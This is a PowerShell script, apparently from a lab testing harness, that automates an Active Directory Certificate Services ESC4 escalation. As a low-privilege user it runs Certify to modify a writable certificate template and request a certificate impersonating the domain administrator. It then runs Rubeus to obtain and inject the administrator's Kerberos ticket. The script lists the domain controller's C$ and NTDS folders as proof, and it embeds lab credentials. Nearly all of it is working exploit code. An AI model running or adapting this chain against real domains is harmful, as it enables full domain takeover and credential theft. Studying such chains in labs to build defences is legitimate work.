<#
W3B-06b-srv01-esc4-windows2.ps1
Wave 3 block 2, ESC4 Windows path, part 2.

Part 1 (W3B-06) showed two things the research file gets wrong in practice:
  - `--client-auth` on an already Client Authentication template REMOVES it;
  - `--manager-approval` on a template that did not require approval TURNS IT
    ON, so the next request is left pending (Request ID 44, disposition 5).
This script clears the approval toggle, re-requests, and completes the chain.

Runs on SRV01 as the local Administrator; Certify as LAB\alice, Rubeus in the
harness session.
#>

param(
    [string]$Mac,
    [string]$UserName = 'LAB\alice',
    [string]$Password = 'P@ssw0rd-alice',
    [string]$Template = 'ESC4-Writable',
    [string]$Upn = 'administrator@lab.local',
    [string]$TargetUser = 'administrator',
    [string]$Sid = 'S-1-5-21-1111111111-2222222222-3333333333-500',
    [int]$RequestAttempts = 8
)

$ErrorActionPreference = 'Continue'
$work = 'C:\lab\w3\esc4'
New-Item -ItemType Directory -Force -Path $work | Out-Null
$log = "$work\attack-windows-2.txt"
$cred = New-Object System.Management.Automation.PSCredential(
    $UserName, (ConvertTo-SecureString $Password -AsPlainText -Force))

function T { param([string]$s) $s | Tee-Object -FilePath $log -Append }
"### ESC4 Windows transcript part 2, $(Get-Date -Format 'dd/MM/yyyy HH:mm:ss') local" | Set-Content -Path $log -Encoding UTF8

function Alice-Certify {
    param([string]$CmdArgs)
    $s = "$work\alice-run.ps1"
    "`$ErrorActionPreference = 'Continue'`n& C:\tools\Certify.exe $CmdArgs`n'exit=' + `$LASTEXITCODE" |
        Set-Content -Path $s -Encoding ASCII
    $o = "$work\alice-out.txt"
    Remove-Item $o -ErrorAction SilentlyContinue
    Start-Process -FilePath 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' `
        -Credential $cred -LoadUserProfile -WindowStyle Hidden -PassThru -Wait `
        -RedirectStandardOutput $o -RedirectStandardError "$work\alice-err.txt" `
        -ArgumentList @('-NoProfile','-NonInteractive','-ExecutionPolicy','Bypass','-File',$s) | Out-Null
    Get-Content $o -Raw
}

T ''
T '########## 7. state with the approval toggle left on ##########'
$enum = Alice-Certify "enum-templates --template $Template"
T (($enum -split "`r?`n" | Where-Object { $_ -match 'Manager Approval|Authorized Signatures|Enrollee Supplies|Extended Key Usage|Vulnerabilities|ESC' }) -join "`n")

T ''
T '########## 8. clear the approval toggle ##########'
T '`$ Certify.exe manage-template --template ESC4-Writable --manager-approval'
T (Alice-Certify "manage-template --template $Template --manager-approval")
$enum2 = Alice-Certify "enum-templates --template $Template"
T (($enum2 -split "`r?`n" | Where-Object { $_ -match 'Manager Approval|Authorized Signatures|Enrollee Supplies|Extended Key Usage|Vulnerabilities|ESC1|ESC4' }) -join "`n")

T ''
T '########## 9. request as alice with a supplied UPN and SID ##########'
$b64 = $null
for ($i = 1; $i -le $RequestAttempts; $i++) {
    Remove-Item "$work\certify-req.txt" -ErrorAction SilentlyContinue
    $cmd3 = "request --ca CA01.lab.local\LAB-CA01-CA --template $Template --upn $Upn --sid $Sid --out-file $work\certify-req.txt"
    T "`$ Certify.exe $cmd3   (attempt $i at $(Get-Date -Format 'HH:mm:ss'))"
    $out = Alice-Certify $cmd3
    ($out -split "`r?`n" | Where-Object { $_ -notmatch '^[A-Za-z0-9+/=]{200,}$' -and $_.Trim() -ne '' }) | ForEach-Object { T "  $_" }

    $cands = @()
    if (Test-Path "$work\certify-req.txt") {
        $cands += (Get-Content "$work\certify-req.txt" -Raw)
    }
    $cands += $out
    foreach ($c in $cands) {
        $cand = ($c -split "`r?`n" | Where-Object { $_ -match '^[A-Za-z0-9+/=]{2000,}$' } | Select-Object -First 1)
        if ($cand) {
            try {
                $bytes = [Convert]::FromBase64String($cand)
                $hdr = ($bytes[0..1] | ForEach-Object { $_.ToString('X2') }) -join ' '
                T ("candidate: {0} chars, {1} bytes, first bytes {2}" -f $cand.Length, $bytes.Length, $hdr)
                if ($bytes.Length -gt 2000 -and $bytes[0] -eq 0x30 -and $bytes[1] -eq 0x82) { $b64 = $cand; break }
            } catch { T 'candidate did not decode as base64' }
        }
    }
    if ($b64) { T ("ACCEPTED base64 PFX: {0} characters" -f $b64.Length); break }
    if ($out -match 'Request ID') { Start-Sleep -Seconds 15 }
}

if (-not $b64) {
    T 'FAIL: no PFX found in the Certify output'
} else {
    Set-Content -Path "$work\esc4-admin.b64" -Value $b64 -Encoding ASCII
    T ''
    T '########## 10. PKINIT with Rubeus, then proof ##########'
    T '--- whoami before ---'
    (cmd /c "whoami 2>&1") | ForEach-Object { T "  $_" }
    T '--- klist before ---'
    (klist 2>&1) | ForEach-Object { T "  $_" }
    T "`$ Rubeus.exe asktgt /user:$TargetUser /domain:lab.local /certificate:<base64 PFX> /getcredentials /ptt /nowrap"
    $rb = & C:\tools\Rubeus.exe asktgt /user:$TargetUser /domain:lab.local /certificate:$b64 /getcredentials /ptt /nowrap 2>&1
    $rb | ForEach-Object { T "$_" }
    T ''
    T '--- klist after ---'
    (klist 2>&1) | ForEach-Object { T "$_" }
    T ''
    T '--- proof: DC system share and a DC-only path ---'
    (cmd /c "dir \\dc01.lab.local\c$ 2>&1") | ForEach-Object { T "$_" }
    (cmd /c "dir \\dc01.lab.local\c$\Windows\NTDS 2>&1") | ForEach-Object { T "$_" }
}
Write-Host 'RESULT: ESC4_WINDOWS2_DONE'
